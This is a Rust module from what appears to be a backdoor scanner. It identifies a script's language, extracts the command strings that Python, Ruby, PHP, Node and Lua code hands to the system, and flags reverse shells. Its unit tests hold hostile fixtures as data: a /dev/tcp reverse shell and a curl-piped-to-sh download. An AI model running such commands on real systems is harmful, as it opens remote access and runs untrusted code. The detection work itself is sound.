//! What scripts in other languages than the shell do that only a backdoor does, read as
//! [`super::scripts`] reads the shell's: the command texts a script hands to the system (Python's
//! `os.system`, `os.popen` and `subprocess`, Ruby's `system` and backquotes, PHP's `shell_exec`,
//! Node's `child_process`, Lua's `os.execute`) are judged as command lines, as Perl's lines are;
//! and a network connection together with a shell is a reverse shell, with the signs of
//! connecting that the command line's `-e` and `-r` code is judged by
//! ([`crate::modules::common::code_connects`]).

use crate::finding::Severity;
use crate::modules::ScanCtx;

pub(super) use crate::modules::common::joined_lines;

/// The languages of scripts that are judged by what they hold.
#[derive(Clone, Copy, PartialEq, Debug)]
pub(super) enum Language {
    Shell,
    Python,
    Perl,
    Ruby,
    Php,
    Node,
    Lua,
}

/// The interpreters named in a `#!` line, by language.
const INTERPRETERS: [(&str, Language); 11] = [
    ("sh", Language::Shell),
    ("bash", Language::Shell),
    ("dash", Language::Shell),
    ("zsh", Language::Shell),
    ("ash", Language::Shell),
    ("busybox", Language::Shell),
    ("python", Language::Python),
    ("perl", Language::Perl),
    ("ruby", Language::Ruby),
    ("php", Language::Php),
    ("lua", Language::Lua),
];

/// File endings that name the language of a script without a `#!` line.
const ENDINGS: [(&str, Language); 8] = [
    (".py", Language::Python),
    (".pl", Language::Perl),
    (".rb", Language::Ruby),
    (".php", Language::Php),
    (".js", Language::Node),
    (".mjs", Language::Node),
    (".cjs", Language::Node),
    (".lua", Language::Lua),
];

/// The language of a script, from its first line (`#!`, or PHP's `<?php`) or its name: `Ok`, or
/// `Err` with the interpreter a `#!` line names that no rule reads.
pub(super) fn language(path: &str, text: &str) -> Result<Language, String> {
    let first = text.lines().next().unwrap_or("");
    if let Some(rest) = first.strip_prefix("#!") {
        let words: Vec<&str> = rest.split_whitespace().collect();
        // `#!/usr/bin/env ruby`: the interpreter is the word after env (and its options)
        let mut named =
            words.iter().map(|w| crate::procinfo::basename(w)).filter(|w| *w != "env" && !w.starts_with('-'));
        let Some(name) = named.next() else { return Err(rest.trim().to_string()) };
        let stem = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        if matches!(name, "node" | "nodejs") {
            return Ok(Language::Node);
        }
        return INTERPRETERS
            .iter()
            .find(|(n, _)| *n == stem || *n == name)
            .map(|(_, language)| *language)
            .ok_or_else(|| name.to_string());
    }
    if first.trim_start().starts_with("<?php") {
        return Ok(Language::Php);
    }
    // a file without `#!` that is run is run by /bin/sh, unless its interpreter is named before it
    Ok(ENDINGS.iter().find(|(ending, _)| path.ends_with(ending)).map_or(Language::Shell, |(_, l)| *l))
}

/// The calls of each language that hand a text to the system's shell, or run a program it names.
fn command_calls(language: Language) -> &'static [&'static str] {
    match language {
        Language::Python => &[
            "os.system",
            "os.popen",
            "subprocess.run",
            "subprocess.call",
            "subprocess.popen",
            "subprocess.check_output",
            "subprocess.check_call",
            "subprocess.getoutput",
            "subprocess.getstatusoutput",
            "commands.getoutput",
        ],
        Language::Ruby => {
            &["system", "exec", "spawn", "io.popen", "open3.popen3", "open3.capture2", "open3.capture3", "%x", "`"]
        }
        Language::Php => &["system", "exec", "shell_exec", "passthru", "popen", "proc_open", "pcntl_exec", "`"],
        Language::Node => &["exec", "execsync", "spawn", "spawnsync", "execfile", "execfilesync"],
        Language::Lua => &["os.execute", "io.popen"],
        Language::Shell | Language::Perl => &[],
    }
}

/// The string at the start of `rest` (after spaces, brackets and a list's `[`): one quoted text,
/// or the texts of a list joined by spaces (`["bash", "-c", "…"]`).
fn strings_at(rest: &str) -> Option<String> {
    let rest = rest.trim_start_matches([' ', '\t', '(']);
    let list = rest.starts_with('[');
    let mut rest = rest.trim_start_matches(['[', ' ']);
    let mut parts: Vec<String> = Vec::new();
    loop {
        let quote = rest.chars().next().filter(|q| "'\"`".contains(*q))?;
        let body = &rest[1..];
        let mut text = String::new();
        let mut end = None;
        let mut chars = body.char_indices();
        while let Some((at, c)) = chars.next() {
            if c == '\\' {
                if let Some((_, n)) = chars.next() {
                    text.push(n);
                }
            } else if c == quote {
                end = Some(at + 1);
                break;
            } else {
                text.push(c);
            }
        }
        parts.push(text);
        let after = &body[end?..];
        let next = after.trim_start();
        match next.strip_prefix(',') {
            Some(more) if list => rest = more.trim_start(),
            _ => break,
        }
    }
    (!parts.is_empty()).then(|| parts.join(" "))
}

/// The command texts a script hands to the system: (the line, the text).
fn command_texts(text: &str, language: Language) -> Vec<(String, String)> {
    let calls = command_calls(language);
    let mut out = Vec::new();
    for line in text.lines().take(20_000) {
        let lower = line.to_ascii_lowercase();
        for call in calls {
            for (at, _) in lower.match_indices(call) {
                let before = lower[..at].chars().next_back();
                // `$db->exec(`, `child.exec` is fine; `subprocess.run` needs its module, a bare name
                // must not be part of another one
                let own_word = call.contains('.')
                    || !before.is_some_and(|c| c.is_ascii_alphanumeric() || "_$>:".contains(c))
                    || language == Language::Node && before == Some('.');
                let after = &line[at + call.len()..];
                let text = if *call == "`" {
                    after.split_once('`').map(|(inside, _)| inside.to_string())
                } else if *call == "%x" {
                    after
                        .strip_prefix(['(', '{', '['])
                        .and_then(|a| a.split_once([')', '}', ']']))
                        .map(|(i, _)| i.to_string())
                } else {
                    // a call with brackets, or Ruby's without (`system "…"`)
                    let starts = after.trim_start().starts_with(['(', '\'', '"', '[']);
                    starts.then(|| strings_at(after)).flatten()
                };
                if let Some(text) = text.filter(|t| own_word && !t.trim().is_empty()) {
                    out.push((line.trim().to_string(), text));
                }
            }
        }
    }
    out
}

/// What the command texts of a script give away, judged as command lines: the serious (High and
/// above), as a line in a starter file would be. A path in a temporary folder is a file name in
/// library code, not a program run from there.
pub(super) fn command_text_issues(ctx: &ScanCtx, text: &str, language: Language) -> Vec<(Severity, String, String)> {
    let mut out = Vec::new();
    for (line, command) in command_texts(text, language) {
        for issue in crate::modules::common::analyze_command(&command, ctx.cfg) {
            if issue.severity >= Severity::High && !issue.reason.starts_with("runs from") {
                out.push((issue.severity, issue.reason, line.clone()));
            }
        }
    }
    out
}

/// Signs that a script starts a shell.
const SHELLS: [&str; 9] =
    ["/bin/sh", "/bin/bash", "\"sh\"", "'sh'", "\"bash\"", "'bash'", "sh -i", "bash -i", "cmd.exe"];

/// A reverse shell in Ruby, PHP, Node or Lua: the script connects (the signs of `-e` and `-r`
/// code), starts a shell, and hands it to the system.
pub(super) fn reverse_shell(text: &str, language: Language) -> Option<(Severity, String, String)> {
    let lower = text.to_ascii_lowercase();
    let connects = crate::modules::common::code_connects(&lower)
        || ["tcpsocket", "socket.tcp(", "stream_socket_client", "net.connect(", "createconnection("]
            .iter()
            .any(|s| lower.contains(s));
    let shell = SHELLS.iter().find(|s| lower.contains(*s))?;
    let runs = command_calls(language).iter().any(|c| lower.contains(c));
    (connects && runs).then(|| {
        let line = text.lines().map(str::trim).find(|l| l.to_ascii_lowercase().contains(shell)).unwrap_or("");
        (
            Severity::Critical,
            "a reverse shell: the script connects over the network and starts a shell".to_string(),
            line.to_string(),
        )
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lines_go_on_as_the_shell_reads_them() {
        assert_eq!(joined_lines(&["curl -s http://x/a |", "sh", "echo"]), ["curl -s http://x/a | sh", "echo"]);
        assert_eq!(joined_lines(&["curl -s http://x/a \\", "| sh"]), ["curl -s http://x/a | sh"]);
        assert_eq!(joined_lines(&["a &&", "b ||", "c", "d"]), ["a && b || c", "d"]);
        assert_eq!(joined_lines(&["# a |", "b"]), ["# a |", "b"]);
    }

    #[test]
    fn the_texts_a_script_hands_to_the_system() {
        let texts = |text: &str, l| command_texts(text, l).into_iter().map(|(_, t)| t).collect::<Vec<_>>();
        assert_eq!(
            texts("os.system(\"bash -i >& /dev/tcp/x/1 0>&1\")", Language::Python),
            ["bash -i >& /dev/tcp/x/1 0>&1"]
        );
        assert_eq!(texts("subprocess.run(['bash', '-c', 'id'])", Language::Python), ["bash -c id"]);
        assert_eq!(texts("system \"ls\"\nx = `id`", Language::Ruby), ["ls", "id"]);
        assert_eq!(texts("$db->exec('DELETE');\nshell_exec('id');", Language::Php), ["id"]);
        assert_eq!(texts("os.execute('id')", Language::Lua), ["id"]);
    }

    #[test]
    fn the_language_of_a_script() {
        assert_eq!(language("/opt/x", "#!/usr/bin/env ruby\n"), Ok(Language::Ruby));
        assert_eq!(language("/opt/x", "#!/usr/bin/python3.13\n"), Ok(Language::Python));
        assert_eq!(language("/opt/x.php", "<?php\n"), Ok(Language::Php));
        assert_eq!(language("/opt/x.js", "const a = 1;\n"), Ok(Language::Node));
        assert_eq!(language("/opt/x", "echo\n"), Ok(Language::Shell));
        assert_eq!(language("/opt/x", "#!/usr/bin/tclsh\n"), Err("tclsh".to_string()));
    }
}
